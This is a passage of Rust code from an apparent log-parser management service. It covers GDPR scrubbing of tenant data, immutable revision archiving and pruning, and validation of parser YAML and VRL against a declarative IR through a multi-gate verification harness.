                    continue;
                }
                // Detect legacy flat revision directory containing `v*.yaml` / `*.meta.json` directly.
                let has_direct_rev_files = fs::read_dir(&pdir)?.any(|e| {
                    e.ok().is_some_and(|de| {
                        de.path().is_file()
                            && de.file_name().to_str().is_some_and(|f| {
                                f.ends_with(".yaml") || f.ends_with(".meta.json")
                            })
                    })
                });
                if has_direct_rev_files {
                    scrub_revision_parser_dir(&pdir, &mut scrubbed)?;
                }
            }
        }
    }

    // 5. Persisted drift-blocked diagnostics (`<dir>/.drift_blocked.json`): scrub entries for tenant.
    let drift_blocked_path = auto_parsers_dir.join(DRIFT_BLOCKED_FILENAME);
    if drift_blocked_path.exists() {
        let raw_db = fs::read_to_string(&drift_blocked_path).with_context(|| {
            format!(
                "GDPR scrub failed reading {}",
                drift_blocked_path.display()
            )
        })?;
        let mut db_val = serde_json::from_str::<serde_json::Value>(&raw_db).with_context(|| {
            format!(
                "GDPR scrub failed parsing malformed {}",
                drift_blocked_path.display()
            )
        })?;
        let mut db_changed = false;
        if let Some(arr) = db_val.as_array_mut() {
            for entry in arr.iter_mut() {
                // `.drift_blocked.json` is serialized as `Vec<((tenant_id, parser_name), DriftBlockedState)>`.
                if let Some(pair) = entry.as_array_mut() {
                    if pair.len() == 2 {
                        let matches_tenant = pair[0]
                            .as_array()
                            .and_then(|k| k.first())
                            .and_then(|v| v.as_str())
                            .map(normalize_tenant_id)
                            .is_some_and(|t| t == effective_tenant);
                        if matches_tenant && scrub_json_strings_for_gdpr(&mut pair[1], scrub) {
                            db_changed = true;
                        }
                        continue;
                    }
                }
                let matches_tenant = entry
                    .get("tenant_id")
                    .and_then(|v| v.as_str())
                    .map(normalize_tenant_id)
                    .is_none_or(|t| t == effective_tenant);
                if matches_tenant && scrub_json_strings_for_gdpr(entry, scrub) {
                    db_changed = true;
                }
            }
        } else if let Some(map) = db_val.as_object_mut() {
            for (k, v) in map.iter_mut() {
                let matches_tenant = v
                    .get("tenant_id")
                    .and_then(|tv| tv.as_str())
                    .map(normalize_tenant_id)
                    .map_or_else(
                        || {
                            k.split_once(':')
                                .is_some_and(|(kt, _)| normalize_tenant_id(kt) == effective_tenant)
                                || effective_tenant == DEFAULT_TENANT_ID
                        },
                        |t| t == effective_tenant,
                    );
                if matches_tenant && scrub_json_strings_for_gdpr(v, scrub) {
                    db_changed = true;
                }
            }
        }
        if db_changed {
            let bytes = serde_json::to_vec_pretty(&db_val)?;
            atomic_write_bytes(&drift_blocked_path, &bytes)?;
            scrubbed += 1;
        }
    }

    Ok(scrubbed)
}

/// Standalone immutable disk revision lister for `<auto_parsers_dir>/.revisions/<sanitized_tenant>/<sanitized_name>/`.
pub fn list_parser_revisions(
    auto_parsers_dir: &Path,
    tenant_id: &str,
    parser_name: &str,
) -> Result<Vec<ParserRevisionEntry>> {
    let effective_tenant = normalize_tenant_id(tenant_id);
    let safe_tenant = sanitize_tenant_dir(&effective_tenant)?;
    let safe_name = sanitize_parser_name(parser_name)?;

    let rev_root = auto_parsers_dir.join(REVISIONS_SUBDIR);
    let rev_dirs: Vec<PathBuf> = collect_matching_tenant_subdirs_best_effort(
        &rev_root,
        &effective_tenant,
        &safe_tenant,
        Some(tenant_id),
    )
    .into_iter()
    .map(|(_, tdir)| tdir.join(&safe_name))
    .filter(|d| d.is_dir())
    .collect();
    if rev_dirs.is_empty() {
        return Ok(Vec::new());
    }

    let active_dir = collect_matching_tenant_subdirs_best_effort(
        auto_parsers_dir,
        &effective_tenant,
        &safe_tenant,
        Some(tenant_id),
    )
    .into_iter()
    .map(|(_, tdir)| tdir.join(&safe_name))
    .find(|d| d.is_dir())
    .unwrap_or_else(|| auto_parsers_dir.join(&safe_tenant).join(&safe_name));
    let active_disabled = active_dir.join(DISABLED_MARKER_FILENAME).is_file();
    let active_meta: Option<ForgePersistedMeta> =
        fs::read_to_string(active_dir.join(FORGE_META_FILENAME))
            .ok()
            .and_then(|s| serde_json::from_str(&s).ok());
    let active_revision = if active_disabled || active_meta.as_ref().is_some_and(|m| m.disabled) {
        None
    } else {
        active_meta.as_ref().map(|m| m.revision)
    };

    let mut entries = Vec::new();
    let mut seen_versions: HashSet<u64> = HashSet::new();
    for rev_dir in rev_dirs {
        for ent in fs::read_dir(&rev_dir)
            .with_context(|| format!("failed to read revisions dir {}", rev_dir.display()))?
        {
            let ent = ent?;
            let path = ent.path();
            if !path.is_file() {
                continue;
            }
            let fname = ent.file_name().to_string_lossy().into_owned();
            let Some(version) = parse_revision_yaml_filename(&fname) else {
                continue;
            };
            // Canonical directory is scanned before legacy mixed-case directories, so canonical
            // wins if the same revision number exists in both.
            if !seen_versions.insert(version) {
                continue;
            }
            let yaml_text = match fs::read_to_string(&path) {
                Ok(s) => s,
                Err(_) => continue,
            };
            let meta_path = rev_dir.join(format!("v{version}.meta.json"));
            let meta: Option<ParserRevisionMeta> = if meta_path.is_file() {
                fs::read_to_string(&meta_path)
                    .ok()
                    .and_then(|s| serde_json::from_str(&s).ok())
            } else {
                None
            };
            let actual_hash = yaml_content_hash(&yaml_text);
            let actual_bytes = yaml_text.len();
            let (source_type, ocsf_version, backend_used, created_at_ms, yaml_hash, rollback_from_version) =
                match meta {
                    Some(m) => {
                        // NEW-P3-01: Never combine on-disk `actual_bytes` with a stale pre-scrub
                        // `m.yaml_hash` (e.g., after an interrupted scrub before metadata rewrite).
                        let consistent_hash = if m.yaml_bytes == actual_bytes
                            && m.yaml_hash == actual_hash
                        {
                            m.yaml_hash
                        } else {
                            actual_hash.clone()
                        };
                        (
                            m.source_type,
                            m.ocsf_version,
                            m.backend_used,
                            m.created_at_ms,
                            consistent_hash,
                            m.rollback_from_version,
                        )
                    }
                    None => {
                        let parsed_yaml = serde_yaml::from_str::<ParserYaml>(&yaml_text).ok();
                        let st = parsed_yaml
                            .as_ref()
                            .and_then(|p| p.match_values.first().cloned())
                            .unwrap_or_else(|| {
                                safe_name
                                    .strip_suffix("_ocsf")
                                    .unwrap_or(&safe_name)
                                    .to_string()
                            });
                        let ver = parsed_yaml
                            .map(|p| p.ocsf_version)
                            .unwrap_or_else(|| "1.10.0".to_string());
                        (
                            st,
                            ver,
                            "archived".to_string(),
                            0,
                            actual_hash,
                            None,
                        )
                    }
                };
            entries.push(ParserRevisionEntry {
                version,
                parser_name: safe_name.clone(),
                tenant_id: effective_tenant.clone(),
                source_type,
                ocsf_version,
                backend_used,
                created_at_ms,
                yaml_bytes: actual_bytes,
                yaml_hash,
                active: active_revision == Some(version),
                file_path: path.display().to_string(),
                rollback_from_version,
            });
        }
    }
    entries.sort_by_key(|e| e.version);
    Ok(entries)
}

/// P1-01: Single shared strict YAML schema validator used identically by API pre-activation
/// checks, live promotion, and cold HPA hydration (`control_plane_sync.rs`) so scalar
/// `match_values` or any typed schema mismatch is rejected consistently before PG persistence
/// AND classified deterministically (never wedging `/readyz`) if encountered in a legacy PG row.
pub fn validate_cold_parser_yaml_schema(
    parser_yaml: &str,
) -> Result<(ocsf_forge::cegis::ParsedParserYaml, ParserYaml)> {
    let parsed = parse_parser_yaml(parser_yaml)?;
    let parsed_yaml_meta: ParserYaml =
        serde_yaml::from_str(parser_yaml).context("invalid parser.yaml metadata")?;
    Ok((parsed, parsed_yaml_meta))
}

/// P1-01: Execute the exact typed empty-registry cold-hydration promotion path
/// (`validate_cold_parser_yaml_schema` + embedded-only `&[]` 5-Gate verification + safe VRL 0.38
/// compile + `ParserRegistry` hot-swap) against an ephemeral empty [`ParserRegistry`] before
/// saving/activating any forged parser in PostgreSQL. Guarantees a promoted revision can ALWAYS
/// hydrate cleanly on a fresh HPA replica.
pub fn dry_run_cold_promote_yaml(
    parser_yaml: &str,
    tenant_id: &str,
    fingerprint: Option<&str>,
    extra_fingerprints: &[String],
    source_hint: Option<&str>,
    is_builtin_override: bool,
) -> Result<ForgeHotSwapResult> {
    dry_run_cold_promote_yaml_with_options(
        parser_yaml,
        tenant_id,
        fingerprint,
        extra_fingerprints,
        source_hint,
        is_builtin_override,
        false,
    )
}

/// Extended variant of [`dry_run_cold_promote_yaml`] honoring an explicitly authorized
/// `allow_raw_vrl` privilege flag (gated strictly at the API boundary for unrestricted
/// platform-global admins).
pub fn dry_run_cold_promote_yaml_with_options(
    parser_yaml: &str,
    tenant_id: &str,
    fingerprint: Option<&str>,
    extra_fingerprints: &[String],
    source_hint: Option<&str>,
    is_builtin_override: bool,
    allow_raw_vrl: bool,
) -> Result<ForgeHotSwapResult> {
    let empty_registry = ParserRegistry::new();
    let bridge = ForgeAutoSynthesizer::offline();
    bridge.promote_parser_yaml_with_replace_mode_and_raw_vrl(
        &empty_registry,
        parser_yaml,
        Some(tenant_id),
        fingerprint,
        extra_fingerprints,
        source_hint,
        &[],
        Some("api_cold_precheck"),
        None,
        false,
        is_builtin_override,
        false,
        allow_raw_vrl,
    )
}

/// Convenience top-level function matching the Wave-5 live ingest contract: builds an env-driven
/// [`ForgeAutoSynthesizer`] (`AutoBackend::from_env()`), runs 5-Gate CEGIS synthesis, refuses
/// promotion if verification fails, persists atomically to `<auto_parsers_dir>/<name>/parser.yaml`,
/// and `< 1 ms` `ArcSwap` hot-swaps strictly for `tenant_id`.
pub async fn forge_and_hotswap_for_tenant(
    registry: &ParserRegistry,
    tenant_id: &str,
    fingerprint: &str,
    samples: &[String],
    auto_parsers_dir: Option<&Path>,
) -> Result<ForgeHotSwapResult> {
    ForgeAutoSynthesizer::from_env()
        .forge_and_hotswap_for_tenant(registry, tenant_id, fingerprint, samples, auto_parsers_dir)
        .await
}

fn normalize_vrl_for_compare(src: &str) -> String {
    src.replace("\r\n", "\n")
        .lines()
        .map(str::trim_end)
        .collect::<Vec<_>>()
        .join("\n")
        .trim()
        .to_string()
}

fn vrl_sources_match(expected_vrl: &str, actual_vrl: &str) -> bool {
    normalize_vrl_for_compare(expected_vrl) == normalize_vrl_for_compare(actual_vrl)
}

/// Validate an arbitrary `parser.yaml` through the full `ocsf-forge` 5-Gate Verification Harness,
/// strict declarative IR recompilation check (rejecting tampered or raw hand-written VRL without
/// `ir:`), AND any embedded golden `samples:` (`expect.class_uid` + active OCSF contract validation).
pub fn validate_parser_yaml(
    parser_yaml: &str,
    external_samples: &[String],
    min_entity_coverage: Option<f64>,
) -> Result<ValidateParserYamlReport> {
    validate_parser_yaml_with_options(parser_yaml, external_samples, min_entity_coverage, false)
}

/// Extended variant of [`validate_parser_yaml`] allowing an explicit privileged `allow_raw_vrl`
/// opt-in for hand-written raw VRL without declarative `ir:` (still strictly sandboxed by
/// `compile_vrl_safe` with `abort`/`assert`/`assert_eq` blocked and all 5 Gates enforced).
pub fn validate_parser_yaml_with_options(
    parser_yaml: &str,
    external_samples: &[String],
    min_entity_coverage: Option<f64>,
    allow_raw_vrl: bool,
) -> Result<ValidateParserYamlReport> {
    validate_parser_yaml_inner(parser_yaml, external_samples, min_entity_coverage, allow_raw_vrl, false)
}

/// `stored_revision`: the parser is an already accepted revision being loaded again (hydration,
/// rollback, reconciliation), not a new submission.
fn validate_parser_yaml_inner(
    parser_yaml: &str,
    external_samples: &[String],
    min_entity_coverage: Option<f64>,
    allow_raw_vrl: bool,
    stored_revision: bool,
) -> Result<ValidateParserYamlReport> {
    #[cfg(test)]
    ocsf_forge::vrl_sandbox::permit_in_process_for_test_harness();
    let contract = OcsfContract::global();
    let parsed = parse_parser_yaml(parser_yaml)?;

    let sample_lines: Vec<String> = if !external_samples.is_empty() {
        external_samples
            .iter()
            .map(|s| s.trim())
            .filter(|s| !s.is_empty())
            .map(ToOwned::to_owned)
            .collect()
    } else {
        parsed
            .golden_samples
            .iter()
            .map(|g| g.raw.trim())
            .filter(|s| !s.is_empty())
            .map(ToOwned::to_owned)
            .collect()
    };

    if sample_lines.is_empty() {
        bail!("no samples provided and parser.yaml contains no embedded golden samples");
    }

    let profile = profile_samples(&sample_lines);
    let mut validation_ir = parsed
        .ir
        .clone()
        .unwrap_or_else(|| placeholder_ir_for_validation(&parsed.name, &profile, contract));
    if validation_ir.vendor_name.trim().is_empty() {
        if let Some(v) = parsed.vendor.as_deref() {
            validation_ir.vendor_name = v.to_string();
        }
    }
    if validation_ir.product_name.trim().is_empty() {
        if let Some(p) = parsed.product.as_deref() {
            validation_ir.product_name = p.to_string();
        }
    }
    let min_cov = clamp_min_entity_coverage(
        min_entity_coverage.unwrap_or(DEFAULT_MIN_ENTITY_COVERAGE),
    );
    let (mut report, compiled_vrl) = ocsf_forge::verifier::verify_parser_with_contract_and_compiled(
        &profile,
        &validation_ir,
        &parsed.parser_vrl,
        &sample_lines,
        min_cov,
        contract,
        parsed.ocsf_auto_normalize,
    );

    // B2: Enforce deterministic IR->VRL equivalence whenever `ir:` is present, and reject
    // hand-written raw VRL without `ir:` unless `allow_raw_vrl` was explicitly granted.
    if let Some(ref ir) = parsed.ir {
        // R2 B2: a valid IR can still hard-code who or where an event came from for a chosen
        // input. Refuse constant identity or endpoint values outright.
        for hit in ocsf_forge::identity_guard::constant_identities(ir) {
            if stored_revision && !hit.direct {
                // An older release accepted this parser. Dropping it on upgrade would send its
                // events to quarantine, so it keeps running until its next edit or repair.
                tracing::warn!(
                    parser = %parsed.name,
                    branch = %hit.branch,
                    path = %hit.path,
                    value = %hit.value,
                    "stored parser sets an identity field to a constant; edit or re-forge it to bind the field to the event"
                );
                continue;
            }
            report.gate1_compile_ok = false;
            report.passed = false;
            report.errors.push(hit.diagnostic());
        }
        if let Err(static_errs) = ir.validate_static() {
            report.gate1_compile_ok = false;
            report.passed = false;
            report.errors.push(Diagnostic {
                gate: "gate1_compile".to_string(),
                code: "IR_STATIC_INVALID".to_string(),
                attribute_path: "$ir".to_string(),
                message: format!(
                    "Embedded declarative IR failed static validation: {}",
                    static_errs.join("; ")
                ),
                suggestion: Some("Fix invalid IR regexes, target paths, or non-scalar constants.".to_string()),
            });
        } else {
            match compile_ir_to_vrl_with_contract(ir, contract) {
                Ok(expected_vrl) => {
                    if !vrl_sources_match(&expected_vrl, &parsed.parser_vrl) {
                        report.gate1_compile_ok = false;
                        report.passed = false;
                        report.errors.push(Diagnostic {
                            gate: "gate1_compile".to_string(),
                            code: "IR_VRL_MISMATCH".to_string(),
                            attribute_path: "$vrl".to_string(),
                            message: "parser_vrl does not match deterministically compiled declarative IR".to_string(),
                            suggestion: Some("Recompile parser_vrl directly from `ir:` via ocsf-forge; manual edits to parser_vrl diverging from `ir:` are rejected.".to_string()),
                        });
                    }
                }
                Err(err) => {
                    report.gate1_compile_ok = false;
                    report.passed = false;
                    report.errors.push(Diagnostic {
                        gate: "gate1_compile".to_string(),
                        code: "IR_COMPILE_ERROR".to_string(),
                        attribute_path: "$ir".to_string(),
                        message: format!("Embedded IR failed deterministic VRL compilation: {err}"),
                        suggestion: None,
                    });
                }
            }
        }
    } else if !allow_raw_vrl {
        report.gate1_compile_ok = false;
        report.passed = false;
        report.errors.push(Diagnostic {
            gate: "gate1_compile".to_string(),
            code: "RAW_VRL_REQUIRES_IR".to_string(),
            attribute_path: "$ir".to_string(),
            message: "parser.yaml omits declarative `ir:`; raw hand-written VRL requires an explicit privileged allow_raw_vrl override".to_string(),
            suggestion: Some("Include the declarative `ir:` specification compiled by ocsf-forge.".to_string()),
        });
    }

    let mut golden_failures = Vec::new();
    let mut golden_passed = 0usize;
    if !parsed.golden_samples.is_empty() {
        match compiled_vrl.as_ref() {
            Some(compiled) => {
                let golden_hints = ocsf_forge::OcsfNormalizeHints {
                    vendor_name: (!validation_ir.vendor_name.trim().is_empty())
                        .then_some(validation_ir.vendor_name.as_str()),
                    product_name: (!validation_ir.product_name.trim().is_empty())
                        .then_some(validation_ir.product_name.as_str()),
                };
                for (idx, g) in parsed.golden_samples.iter().enumerate() {
                    match ocsf_forge::verifier::execute_vrl_on_sample_normalized_with_hints(
                        &compiled,
                        &g.raw,
                        contract,
                        parsed.ocsf_auto_normalize,
                        golden_hints,
                    ) {
                        Ok(out) => {
                            let actual = out.get("class_uid").and_then(JsonValue::as_u64);
                            let actual_activity = out.get("activity_id").and_then(JsonValue::as_u64);
                            let validation = contract.validate_event(&out);
                            let class_ok = actual == Some(u64::from(g.expect_class_uid));
                            let activity_ok = match g.expect_activity_id {
                                Some(exp_act) => actual_activity == Some(u64::from(exp_act)),
                                None => true,
                            };
                            let contract_ok = validation.valid && validation.errors.is_empty();
                            if class_ok && activity_ok && contract_ok {
                                golden_passed += 1;
                            } else {
                                if !class_ok {
                                    golden_failures.push(format!(
                                        "golden[{idx}] expected class_uid={}, got {:?}",
                                        g.expect_class_uid, actual
                                    ));
                                }
                                if !activity_ok {
                                    golden_failures.push(format!(
                                        "golden[{idx}] expected activity_id={:?}, got {:?}",
                                        g.expect_activity_id, actual_activity
                                    ));
                                }
                                if !contract_ok {
                                    golden_failures.push(format!(
                                        "golden[{idx}] failed OCSF {} contract ({} errors)",
                                        contract.version(),
                                        validation.errors.len()
                                    ));
                                }
                            }
                        }
                        Err(err) => {
                            golden_failures.push(format!("golden[{idx}] runtime error: {err}"));
                        }
                    }
                }
            }
            None => {
                let compile_err = report
                    .errors
                    .iter()
                    .find(|e| e.code == "VRL_COMPILE_ERROR")
                    .map(|e| e.message.as_str())
                    .unwrap_or("Gate-1 VRL compile failed");
                golden_failures.push(format!("safe VRL compile failed: {compile_err}"));
            }
        }
    }

    let ir_branch_count = parsed.ir.as_ref().map_or(0, |ir| ir.router.branches.len());
    let embedded_golden_cap =
        ocsf_forge::vrl_compiler::recommended_embedded_golden_cap(ir_branch_count);
    let input_golden_count = parsed.golden_samples.len().max(sample_lines.len());
    let mut advisory_warnings = Vec::new();
    if input_golden_count > embedded_golden_cap {
        let msg = format!(
            "input supplies {input_golden_count} golden/sample events, exceeding the embedded cold-replay cap of {embedded_golden_cap}; promotion retains up to {embedded_golden_cap} samples stratified round-robin across exercised IR branches"
        );
        report.warnings.push(Diagnostic {
            gate: "gate2_runtime".to_string(),
            code: "GOLDEN_CAP_EXCEEDED".to_string(),
            attribute_path: "$samples".to_string(),
            message: msg.clone(),
            suggestion: Some(format!(
                "Supply at most {embedded_golden_cap} representative samples covering all IR branches, or rely on round-robin branch stratification during promotion."
            )),
        });
        advisory_warnings.push(msg);
    }

    let all_ok = report.passed && golden_failures.is_empty();
    Ok(ValidateParserYamlReport {
        parser_name: parsed.name,
        ocsf_version: contract.version().to_string(),
        passed: all_ok,
        golden_total: parsed.golden_samples.len(),
        golden_passed,
        golden_failures,
        embedded_golden_cap,
        warnings: advisory_warnings,
        verification: report,
    })
}

/// Persist `<auto_parsers_dir>/<safe_tenant>/<safe_name>/parser.yaml` and `forge_meta.json`
/// atomically using write-to-temp + `sync_all()` + `rename()` AND archive both any previously
/// unarchived version and the new version immutably under
/// `<auto_parsers_dir>/.revisions/<safe_tenant>/<safe_name>/v<N>.yaml` + `v<N>.meta.json` so no
/// promoted parser revision is ever blindly overwritten.
fn persist_parser_atomic_with_archive(
    auto_parsers_dir: &Path,
    safe_tenant: &str,
    safe_name: &str,
    parser_yaml: &str,
    meta: &mut ForgePersistedMeta,
    rollback_from_version: Option<u64>,
) -> Result<(PathBuf, u64)> {
    let parser_dir = auto_parsers_dir.join(safe_tenant).join(safe_name);
    fs::create_dir_all(&parser_dir).with_context(|| {
        format!(
            "failed to create auto_parsers directory {}",
            parser_dir.display()
        )
    })?;

    let rev_dir = auto_parsers_dir
        .join(REVISIONS_SUBDIR)
        .join(safe_tenant)
        .join(safe_name);
    fs::create_dir_all(&rev_dir).with_context(|| {
        format!(
            "failed to create parser revisions directory {}",
            rev_dir.display()
        )
    })?;

    let rev_root = auto_parsers_dir.join(REVISIONS_SUBDIR);
    let mut max_ver = highest_archived_version(&rev_dir)?;
    for (_, legacy_tdir) in collect_matching_tenant_subdirs_best_effort(
        &rev_root,
        &normalize_tenant_id(&meta.tenant_id),
        safe_tenant,
        Some(&meta.tenant_id),
    ) {
        let legacy_rev_dir = legacy_tdir.join(safe_name);
        if legacy_rev_dir != rev_dir && legacy_rev_dir.is_dir() {
            max_ver = max_ver.max(highest_archived_version(&legacy_rev_dir)?);
        }
    }

    // Archive any existing active `parser.yaml` on disk if it is not already captured in `.revisions/`
    // so nothing is ever blindly overwritten!
    let yaml_path = parser_dir.join(PARSER_YAML_FILENAME);
    let meta_path = parser_dir.join(FORGE_META_FILENAME);
    if yaml_path.is_file() {
        if let Ok(prev_yaml) = fs::read_to_string(&yaml_path) {
            let already_archived = if max_ver > 0 {
                fs::read_to_string(rev_dir.join(format!("v{max_ver}.yaml")))
                    .is_ok_and(|archived| archived == prev_yaml)
            } else {
                false
            };
            if !already_archived {
                max_ver += 1;
                let prev_meta: Option<ForgePersistedMeta> = if meta_path.is_file() {
                    fs::read_to_string(&meta_path)
                        .ok()
                        .and_then(|s| serde_json::from_str(&s).ok())
                } else {
                    None
                };
                let prev_rev_meta = ParserRevisionMeta {
                    version: max_ver,
                    parser_name: prev_meta
                        .as_ref()
                        .map(|m| m.parser_name.clone())
                        .unwrap_or_else(|| safe_name.to_string()),
                    source_type: prev_meta
                        .as_ref()
                        .map(|m| m.source_type.clone())
                        .unwrap_or_else(|| meta.source_type.clone()),
                    ocsf_version: prev_meta
                        .as_ref()
                        .map(|m| m.ocsf_version.clone())
                        .unwrap_or_else(|| meta.ocsf_version.clone()),
                    tenant_id: prev_meta
                        .as_ref()
                        .map(|m| m.tenant_id.clone())
                        .unwrap_or_else(|| meta.tenant_id.clone()),
                    fingerprints: prev_meta
                        .as_ref()
                        .map(|m| m.fingerprints.clone())
                        .unwrap_or_default(),
                    backend_used: prev_meta
                        .as_ref()
                        .map(|m| m.backend_used.clone())
                        .unwrap_or_else(|| "previous".to_string()),
                    created_at_ms: prev_meta
                        .as_ref()
                        .map(|m| m.updated_at_ms)
                        .unwrap_or_else(|| chrono::Utc::now().timestamp_millis()),
                    yaml_bytes: prev_yaml.len(),
                    yaml_hash: yaml_content_hash(&prev_yaml),
                    baseline_unmapped_keys: prev_meta
                        .as_ref()
                        .map(|m| m.baseline_unmapped_keys.clone())
                        .unwrap_or_default(),
                    ir: prev_meta.as_ref().and_then(|m| m.ir.clone()),
                    is_builtin_override: prev_meta.as_ref().is_some_and(|m| m.is_builtin_override),
                    rollback_from_version: None,
                };
                write_immutable_revision(&rev_dir, max_ver, &prev_yaml, &prev_rev_meta)?;
            }
        }
    }

    let new_ver = max_ver + 1;
    meta.revision = new_ver;
    meta.disabled = false;

    // P0-09 Part A: Defense-in-depth — sanitize any unsanitized golden samples before archiving
    // to local disk or `.revisions/` (idempotent no-op when goldens are already sanitized).
    let effective_yaml: std::borrow::Cow<'_, str> =
        match ocsf_forge::vrl_compiler::sanitize_parser_yaml_goldens(parser_yaml, None) {
            Ok((clean, true)) => std::borrow::Cow::Owned(clean),
            _ => std::borrow::Cow::Borrowed(parser_yaml),
        };
    if let Some(ref mut ir) = meta.ir {
        for g in &mut ir.golden_samples {
            g.raw = ocsf_forge::vrl_compiler::sanitize_golden_sample_raw(&g.raw);
        }
    }

    let new_rev_meta = ParserRevisionMeta {
        version: new_ver,
        parser_name: meta.parser_name.clone(),
        source_type: meta.source_type.clone(),
        ocsf_version: meta.ocsf_version.clone(),
        tenant_id: meta.tenant_id.clone(),
        fingerprints: meta.fingerprints.clone(),
        backend_used: meta.backend_used.clone(),
        created_at_ms: meta.updated_at_ms,
        yaml_bytes: effective_yaml.len(),
        yaml_hash: yaml_content_hash(&effective_yaml),
        baseline_unmapped_keys: meta.baseline_unmapped_keys.clone(),
        ir: meta.ir.clone(),
        is_builtin_override: meta.is_builtin_override,
        rollback_from_version,
    };
    write_immutable_revision(&rev_dir, new_ver, &effective_yaml, &new_rev_meta)?;

    atomic_write_bytes(&yaml_path, effective_yaml.as_bytes())?;

    let meta_json =
        serde_json::to_vec_pretty(meta).context("failed to serialize forge_meta.json")?;
    atomic_write_bytes(&meta_path, &meta_json)?;

    // Prune oldest archived revisions beyond the configured retention cap (best-effort; never
    // removes `new_ver` and never fails a committed promotion). Because `new_ver` always remains,
    // `highest_archived_version` stays strictly monotonic.
    let max_revisions = configured_max_archived_revisions();
    if max_revisions > 0 {
        if let Err(err) = prune_archived_revisions(&rev_dir, max_revisions, new_ver) {
            tracing::warn!(
                rev_dir = %rev_dir.display(),
                max_revisions,
                error = %err,
                "failed to prune old parser revisions beyond retention cap"
            );
        }
    }

    // Promoting or rolling back makes the parser active; clear any stale `.disabled` marker.
    let disabled_marker = parser_dir.join(DISABLED_MARKER_FILENAME);
    if disabled_marker.exists() {
        let _ = fs::remove_file(&disabled_marker);
    }

    Ok((yaml_path, new_ver))
}

fn configured_max_archived_revisions() -> usize {
    match std::env::var(ENV_FORGE_MAX_REVISIONS) {
        Ok(raw) => match raw.trim().parse::<usize>() {
            Ok(v) => v,
            Err(_) => DEFAULT_MAX_ARCHIVED_REVISIONS,
        },
        Err(_) => DEFAULT_MAX_ARCHIVED_REVISIONS,
    }
}

/// Remove the oldest `v<N>.yaml` + `v<N>.meta.json` archive pairs in `rev_dir` whenever more than
/// `max_keep` archived revisions exist. Always retains `keep_version` (and the newest revisions) so
/// monotonic revision numbering via [`highest_archived_version`] is preserved.
fn prune_archived_revisions(rev_dir: &Path, max_keep: usize, keep_version: u64) -> Result<usize> {
    if max_keep == 0 || !rev_dir.is_dir() {
        return Ok(0);
    }
    let mut versions: Vec<u64> = Vec::new();
    for ent in fs::read_dir(rev_dir)
        .with_context(|| format!("failed to scan revisions dir {}", rev_dir.display()))?
    {
        let ent = ent?;
        let fname = ent.file_name().to_string_lossy().into_owned();
        if let Some(v) = parse_revision_yaml_filename(&fname) {
            versions.push(v);
        }
    }
    if versions.len() <= max_keep {
        return Ok(0);
    }
    versions.sort_unstable();
    let mut to_remove = versions.len() - max_keep;
    let mut removed = 0usize;
    for v in versions {
        if to_remove == 0 {
            break;
        }
        if v == keep_version {
            continue;
        }
        let yaml = rev_dir.join(format!("v{v}.yaml"));
        let meta = rev_dir.join(format!("v{v}.meta.json"));
        let yaml_removed = fs::remove_file(&yaml).is_ok();
        let meta_removed = fs::remove_file(&meta).is_ok();
        if yaml_removed || meta_removed {
            removed += 1;
        }
        to_remove -= 1;
    }
    Ok(removed)
}

fn write_immutable_revision(
    rev_dir: &Path,
    version: u64,
    yaml: &str,
    rev_meta: &ParserRevisionMeta,
) -> Result<()> {
    let rev_yaml_path = rev_dir.join(format!("v{version}.yaml"));
    if rev_yaml_path.exists() {
        bail!(
            "refusing to overwrite immutable revision file {}",
            rev_yaml_path.display()
        );
    }
    atomic_write_bytes(&rev_yaml_path, yaml.as_bytes())?;
    let rev_meta_path = rev_dir.join(format!("v{version}.meta.json"));
    let meta_json =
        serde_json::to_vec_pretty(rev_meta).context("failed to serialize revision meta")?;
    atomic_write_bytes(&rev_meta_path, &meta_json)?;
    Ok(())
}

fn highest_archived_version(rev_dir: &Path) -> Result<u64> {
    if !rev_dir.is_dir() {
        return Ok(0);
    }
    let mut max_ver = 0u64;
    for ent in fs::read_dir(rev_dir)
        .with_context(|| format!("failed to scan revisions dir {}", rev_dir.display()))?
    {
        let ent = ent?;
        let fname = ent.file_name().to_string_lossy().into_owned();
        if let Some(v) = parse_revision_yaml_filename(&fname) {
            max_ver = max_ver.max(v);
        }
    }
    Ok(max_ver)
}

fn parse_revision_yaml_filename(fname: &str) -> Option<u64> {
    let rest = fname.strip_prefix('v')?.strip_suffix(".yaml")?;
    if rest.is_empty() || !rest.bytes().all(|b| b.is_ascii_digit()) {
        return None;
    }
    rest.parse::<u64>().ok().filter(|&v| v > 0)
}

fn yaml_content_hash(yaml: &str) -> String {
    format!("xxh3:{:016x}", xxh3_64(yaml.as_bytes()))
}

fn samples_sha256(samples: &[String]) -> Option<String> {
    let non_empty: Vec<&str> = samples
        .iter()
        .map(|s| s.trim())
        .filter(|s| !s.is_empty())
        .collect();
    if non_empty.is_empty() {
        return None;
    }
    let mut buf = Vec::new();
    for s in non_empty {
        buf.extend_from_slice(&(s.len() as u64).to_le_bytes());
        buf.extend_from_slice(s.as_bytes());
    }
    Some(crate::ingest::enrich::sha256_hex(&buf))
}

fn build_promote_cache_from_yaml(
    parser_yaml: &str,
    safe_name: &str,
    samples: &[String],
) -> Option<TrackedPromoteCache> {
    if parser_yaml.is_empty() {
        return None;
    }
    let parsed = parse_parser_yaml(parser_yaml).ok()?;
    let parsed_yaml_meta: ParserYaml = serde_yaml::from_str(parser_yaml).ok()?;
    let yaml_default_source_type = parsed
        .source_type
        .clone()
        .or_else(|| parsed_yaml_meta.match_values.first().cloned())
        .unwrap_or_else(|| {
            safe_name
                .strip_suffix("_ocsf")
                .unwrap_or(safe_name)
                .to_string()
        });
    let yaml_embedded_fingerprints: Vec<String> = parsed
        .golden_samples
        .iter()
        .map(|g| g.raw.trim())
        .filter(|s| !s.is_empty())
        .map(structural_fingerprint)
        .collect::<BTreeSet<_>>()
        .into_iter()
        .collect();
    Some(TrackedPromoteCache {
        yaml_sha256: crate::ingest::enrich::sha256_hex(parser_yaml.as_bytes()),
        yaml_default_source_type,
        yaml_embedded_fingerprints,
        last_samples_sha256: samples_sha256(samples),
    })
}

// =============================================================================
// Budgeted Self-Healing ForgeDaemon (NAN-6098 Workstream C)
// =============================================================================

/// Default background scan interval for [`ForgeDaemon`] (`60s`).
pub const DEFAULT_FORGE_DAEMON_INTERVAL_SECS: u64 = 60;
/// Default minimum quarantined events required before auto-forging a bucket (`10`).
pub const DEFAULT_FORGE_DAEMON_MIN_SAMPLES: usize = 10;
/// Default per-tenant daily LLM call circuit breaker ceiling (`20` calls/day).
pub const DEFAULT_FORGE_DAEMON_MAX_LLM_CALLS_PER_TENANT_PER_DAY: u32 = 20;
/// Default per-tenant daily USD circuit breaker ceiling (`$5.00`/day).
